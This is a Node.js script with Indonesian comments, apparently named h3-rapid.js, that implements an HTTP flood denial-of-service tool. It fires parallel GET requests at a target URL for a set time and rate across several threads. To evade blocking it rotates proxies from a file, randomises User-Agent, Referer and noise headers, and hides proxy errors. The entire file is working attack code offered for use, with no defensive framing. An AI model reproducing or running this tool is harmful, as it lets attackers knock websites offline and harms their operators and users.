const axios = require('axios');
const https = require('https');
const fs = require('fs');
const { SocksProxyAgent } = require('socks-proxy-agent');  // SOCKS proxy
const { HttpsProxyAgent } = require('https-proxy-agent');
const { CookieJar } = require('tough-cookie');
const { wrapper } = require('axios-cookiejar-support');

// Memuat file proxy
function loadProxies(proxyFile) {
    return fs.readFileSync(proxyFile, 'utf-8').split('\n').filter(Boolean);
}

// Mendapatkan random User-Agent
const userAgents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.82 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Firefox/87.0 Safari/537.36",
    // Tambahkan lebih banyak user-agents yang realistis
];

function getRandomUserAgent() {
    return userAgents[Math.floor(Math.random() * userAgents.length)];
}

// Mendapatkan random Referer
const referers = [
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://duckduckgo.com/",
    // Tambahkan lebih banyak referer yang umum
];

function getRandomReferer() {
    return referers[Math.floor(Math.random() * referers.length)];
}

// Mendapatkan random GREASE value untuk TLS
function getRandomGreaseValue() {
    const greaseValues = [0x0A0A, 0x1A1A, 0x2A2A];  // GREASE value acak
    return greaseValues[Math.floor(Math.random() * greaseValues.length)];
}

// Fungsi utama untuk mengirim request
async function sendRequest(url, proxyList) {
    const proxy = proxyList[Math.floor(Math.random() * proxyList.length)];  // Ambil proxy acak
    const agent = proxy.startsWith('socks') ? new SocksProxyAgent(proxy) : new HttpsProxyAgent(`http://${proxy}`);

    const headers = {
        'User-Agent': getRandomUserAgent(),
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9,application/json,application/xml,application/xhtml+xml,text/css,text/javascript,application/javascript',
        'Accept-Encoding': 'gzip, deflate, br',
        'Accept-Language': 'en-US,en;q=0.5',
        'Referer': getRandomReferer(),
        'DNT': '1',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
        'Sec-Fetch-Site': 'same-origin',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Dest': 'document',
        'TE': 'Trailers',
        'X-Grease-Random': getRandomGreaseValue(),
        'X-Random-Noise': Math.random().toString(36).substring(7)  // Nilai noise acak
    };

    const jar = new CookieJar();
    const client = wrapper(axios.create({ jar }));

    try {
        await client({
            method: 'GET',
            url: url,
            headers: headers,
            httpsAgent: agent,  // Set agent untuk proxy
            timeout: Math.random() * 10000 + 5000,  // Random timeout antara 5-15 detik
        });
        console.log('Request berhasil');
    } catch (error) {
        // Hilangkan log error proxy
        // console.error('Request gagal:', error.message); 
    }
}

// Fungsi untuk menjalankan beberapa request secara paralel
async function sendMultipleRequests(url, time, rate, proxyFile) {
    const proxyList = loadProxies(proxyFile);  // Ambil proxy dari file
    const startTime = Date.now();

    while (Date.now() - startTime < time * 1000) {  // Jalankan selama 'time' detik
        for (let i = 0; i < rate; i++) {
            setTimeout(() => sendRequest(url, proxyList), i * 100);  // Kirim request dengan delay
        }
        await new Promise(r => setTimeout(r, 1000));  // Tunggu 1 detik sebelum loop berikutnya
    }
}

// Jalankan skrip: node h3-rapid.js <url> <time> <rate> <threads> <proxyFile>
const args = process.argv.slice(2);
const url = args[0];
const time = parseInt(args[1]);
const rate = parseInt(args[2]);
const threads = parseInt(args[3]);
const proxyFile = args[4];

// Jalankan beberapa thread paralel
for (let i = 0; i < threads; i++) {
    sendMultipleRequests(url, time, rate, proxyFile);
}   